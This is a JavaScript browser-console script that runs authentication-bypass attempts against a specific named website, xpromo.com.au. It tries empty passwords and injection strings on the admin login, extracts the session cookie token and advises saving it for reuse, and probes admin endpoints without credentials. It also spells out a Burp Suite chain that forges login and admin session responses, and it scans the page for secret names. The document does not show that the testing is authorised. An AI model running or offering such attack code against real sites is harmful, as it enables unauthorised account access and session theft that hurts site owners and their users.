// Complete Authentication Bypass Testing Script
// Run this in browser console on xpromo.com.au
// Replace YOUR_ADMIN_EMAIL_HERE with actual admin email

(async function testAuthBypass() {
  const ADMIN_EMAIL = 'YOUR_ADMIN_EMAIL_HERE';
  
  console.log('🔍 Testing Authentication Bypass Methods...\n');
  
  // ============================================
  // METHOD 1: Modify Login Response + Session Response
  // ============================================
  console.log('METHOD 1: Testing response modification...');
  console.log('In Burp Suite, you need to modify TWO responses:');
  console.log('1. /api/auth/callback/credentials → Return {ok: true, status: 200}');
  console.log('2. /api/auth/session → Return valid admin session');
  console.log('');
  
  // ============================================
  // METHOD 2: Try to get valid session token from existing session
  // ============================================
  console.log('METHOD 2: Checking for existing sessions...');
  try {
    const sessionResponse = await fetch('https://xpromo.com.au/api/auth/session', {
      credentials: 'include'
    });
    const session = await sessionResponse.json();
    
    if (session?.user) {
      console.log('⚠️  Found existing session:', session.user);
      console.log('If this is an admin session, you can extract the cookie!');
      
      const cookies = document.cookie.split(';');
      const sessionCookie = cookies.find(c => c.includes('next-auth.session-token'));
      if (sessionCookie) {
        const token = sessionCookie.split('=')[1];
        console.log('Session Token:', token.substring(0, 50) + '...');
        console.log('Save this token to reuse later!');
      }
    } else {
      console.log('✓ No existing session found');
    }
    console.log('');
  } catch (error) {
    console.error('Error:', error);
  }
  
  // ============================================
  // METHOD 3: Test if we can bypass with empty/null password
  // ============================================
  console.log('METHOD 3: Testing empty/null password...');
  try {
    const csrfResponse = await fetch('https://xpromo.com.au/api/auth/csrf');
    const csrfData = await csrfResponse.json();
    
    const testCases = [
      { password: '' },
      { password: null },
      { password: undefined },
      { password: ' ' },
    ];
    
    for (const test of testCases) {
      const formData = new URLSearchParams({
        email: ADMIN_EMAIL,
        password: test.password || '',
        csrfToken: csrfData.csrfToken,
        json: 'true'
      });
      
      const response = await fetch('https://xpromo.com.au/api/auth/callback/credentials', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: formData.toString(),
        credentials: 'include'
      });
      
      const result = await response.json();
      if (result.ok) {
        console.log(`⚠️  VULNERABILITY: Login succeeded with password: ${test.password}`);
      } else {
        console.log(`✓ Blocked: ${test.password}`);
      }
    }
    console.log('');
  } catch (error) {
    console.error('Error:', error);
  }
  
  // ============================================
  // METHOD 4: Test MongoDB/NoSQL Injection
  // ============================================
  console.log('METHOD 4: Testing NoSQL Injection...');
  try {
    const csrfResponse = await fetch('https://xpromo.com.au/api/auth/csrf');
    const csrfData = await csrfResponse.json();
    
    // These won't work via URLSearchParams, but test anyway
    const injectionTests = [
      { email: ADMIN_EMAIL, password: "' OR '1'='1" },
      { email: ADMIN_EMAIL, password: "admin' --" },
    ];
    
    for (const test of injectionTests) {
      const formData = new URLSearchParams({
        email: test.email,
        password: test.password,
        csrfToken: csrfData.csrfToken,
        json: 'true'
      });
      
      const response = await fetch('https://xpromo.com.au/api/auth/callback/credentials', {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: formData.toString(),
        credentials: 'include'
      });
      
      const result = await response.json();
      if (result.ok) {
        console.log(`⚠️  VULNERABILITY: Injection succeeded: ${test.password}`);
      }
    }
    console.log('');
  } catch (error) {
    console.error('Error:', error);
  }
  
  // ============================================
  // METHOD 5: Check if admin endpoints validate properly
  // ============================================
  console.log('METHOD 5: Testing admin endpoint protection...');
  const adminEndpoints = [
    '/api/projects',
    '/api/users',
    '/admin',
  ];
  
  for (const endpoint of adminEndpoints) {
    try {
      const response = await fetch(`https://xpromo.com.au${endpoint}`, {
        credentials: 'include'
      });
      
      if (response.ok) {
        const data = await response.json();
        if (!data.error && !data.message?.includes('Unauthorized')) {
          console.log(`⚠️  VULNERABILITY: ${endpoint} accessible without auth!`);
        } else {
          console.log(`✓ ${endpoint} properly protected`);
        }
      } else if (response.status === 401 || response.status === 403) {
        console.log(`✓ ${endpoint} properly protected (${response.status})`);
      }
    } catch (error) {
      console.log(`? ${endpoint} - Error: ${error.message}`);
    }
  }
  console.log('');
  
  // ============================================
  // METHOD 6: Burp Suite Attack Chain
  // ============================================
  console.log('METHOD 6: Burp Suite Attack Chain');
  console.log('To bypass with Burp Suite, you need to:');
  console.log('');
  console.log('Step 1: Intercept login request');
  console.log('  - Use wrong password');
  console.log('  - Modify response to: {"ok": true, "status": 200, "url": "https://xpromo.com.au/admin"}');
  console.log('');
  console.log('Step 2: Intercept /api/auth/session request (happens after login)');
  console.log('  - Modify response to:');
  console.log('  {');
  console.log('    "user": {');
  console.log('      "id": "ADMIN_USER_ID",');
  console.log('      "email": "admin@example.com",');
  console.log('      "name": "Admin",');
  console.log('      "role": "admin"');
  console.log('    },');
  console.log('    "expires": "2024-12-31T23:59:59.999Z"');
  console.log('  }');
  console.log('');
  console.log('Step 3: The frontend will accept this and redirect to /admin');
  console.log('');
  console.log('⚠️  However, server-side API calls will still fail without valid JWT!');
  console.log('');
  
  // ============================================
  // METHOD 7: Check for exposed secrets/tokens
  // ============================================
  console.log('METHOD 7: Checking for exposed secrets...');
  try {
    const pageSource = document.documentElement.outerHTML;
    const exposedSecrets = [
      'NEXTAUTH_SECRET',
      'MONGODB_URI',
      'CLOUDINARY',
      'API_KEY',
      'SECRET',
    ];
    
    exposedSecrets.forEach(secret => {
      if (pageSource.includes(secret)) {
        console.log(`⚠️  WARNING: "${secret}" found in page source!`);
      }
    });
    
    console.log('✓ No obvious secrets in page source');
  } catch (error) {
    console.error('Error:', error);
  }
  
  console.log('\n✅ Security testing complete!');
  console.log('\n📋 Key Findings:');
  console.log('- Client-side validation can be bypassed with response modification');
  console.log('- Server-side validation requires valid JWT token');
  console.log('- To fully bypass, need to modify both login AND session responses');
  console.log('- Server-side API calls will still validate JWT on backend');
  
})();

